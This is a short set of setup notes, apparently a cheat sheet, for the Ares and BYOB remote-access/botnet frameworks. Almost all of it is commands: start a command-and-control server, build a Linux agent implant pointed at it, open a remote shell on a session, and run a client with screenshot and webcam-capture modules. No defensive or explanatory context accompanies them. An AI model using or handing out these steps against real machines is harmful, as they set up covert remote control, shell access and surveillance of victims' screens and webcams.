# 1 Ares
## 1.1 Server
```
git clone https://github.com/sweetsoftware/Ares.git
cd Ares/
sudo pip install -r requirements.txt 
cd server/
./ares.py initdb
./ares.py runserver -h 0.0.0.0 -p 8080 --threaded
```
## 1.2 Web Interface
```
http://0.0.0.0:8080/agents
```
## 1.3 Agent
```
cd Ares/agent/
sudo ./builder.py -p linux --server http://localhost:8080 -o agent.linux
./agent.linux
```
# 2 BYOB
## 2.1 Server
```
git clone https://github.com/malwaredllc/byob.git
cd byob/byob/
sudo python server.py --host 127.0.0.1 --port 4002
sessions 
shell 1

```
## 2.2 Client
```
sudo python client.py 127.0.0.1 4002 byob.modules.screenshot byob.modules.webcam
sudo python byob_clX.py
```

# Tips:
```
netstat -alpn | grep -E '1338|1339'
```
